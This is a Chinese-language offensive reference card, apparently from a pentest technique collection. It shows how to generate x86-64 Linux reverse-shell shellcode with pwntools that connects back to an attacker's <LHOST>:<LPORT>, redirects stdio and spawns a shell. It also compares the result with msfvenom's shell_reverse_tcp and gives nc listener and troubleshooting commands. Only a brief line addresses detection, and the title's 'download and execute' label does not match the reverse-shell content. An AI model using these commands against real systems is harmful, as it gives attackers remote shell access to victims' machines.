# Linux 下载与执行片段（R-SHC-13）

- 服务：Linux x86-64 反连 shellcode（pwntools 生成） ｜ 端口：`<LPORT>`/tcp（回连） ｜ 动作：拼接 connect + dup2 + execve 片段并与 msfvenom 载荷对比 ｜ 工具：`pwntools`（`shellcraft`、`asm`）、`msfvenom`、`nc` ｜ 适用系统与版本：Linux x86-64；pwntools 4.x（Kali Rolling）；msfvenom 6.5.x ｜ 前提：目标能回连攻击方；已知 `<LHOST>:<LPORT>`，攻击方已监听 ｜ 占位符：`<LHOST>`、`<LPORT>` ｜ 证据状态：靶场实测

## 生成 connect + dupsh 片段

`python3 -c "from pwn import context, asm, shellcraft; context.clear(arch='amd64', os='linux'); sc = asm(shellcraft.amd64.linux.connect('<LHOST>', <LPORT>) + shellcraft.amd64.linux.dupsh()); print(len(sc)); print(sc.hex()[:80])"`
条件：已安装 pwntools，需要为 x86-64 Linux 生成“回连 + 重定向 stdio + execve”的裸字节时使用；把 `<LHOST>`、`<LPORT>` 换成自己的监听地址与端口。
作用：`context.clear(arch='amd64', os='linux')` 指定目标架构与平台；`shellcraft.amd64.linux.connect(host, port)` 生成 `socket`+`connect` 桩，`shellcraft.amd64.linux.dupsh()` 生成三次 `dup2`（0/1/2）+ `execve`，`asm` 把两段拼成字节流；`print(len(sc))` 打印片段长度，`sc.hex()[:80]` 打印前 80 个十六进制字符供核对。

判读：`connect` 段是 `socket`→`connect` 两个系统调用；`dupsh` 段是 `dup2` 三次（0/1/2）+ `execve`。整体不含 libc 依赖（直接 syscall），所以不依赖目标库版本。

## 与 msfvenom 载荷的差异

- `msfvenom -p linux/x64/shell_reverse_tcp` 生成的是 staged/stageless 的 ELF 或 raw，行为相同（connect 后 dupsh），但包含额外兼容逻辑，体积比手写片段大。
- 手写片段不含分段 stager；若网络不稳需重连，需要另做 stager。

## 预期输出与失败分支

- 生成成功：打印片段长度（随 pwntools 版本与 `connect` 参数略有差异）与十六进制前缀，无异常退出。
- 连接后立即断开：监听端没开或 `dupsh` 缺 `dup2(0)`，用 `nc -lvnp <LPORT>` 看是否收到连接。
- 体积异常/地址写死：`connect(host, port)` 的 host 是定长字节串，非 ASCII 地址需另传数值地址。

## 对应检测观测

- 目标进程的外连 socket 与 `dup2`/`execve` 调用链；网络侧为固定端口 TCP 反连。

## 来源与许可

- 项目自行补写，MIT 许可；生成片段在 Kali Rolling 2026.3 的 pwntools 环境靶场实测，实际回连与 dupsh 行为为文档核对；shellcraft 生成逻辑见 pwntools 文档（MIT 许可）。
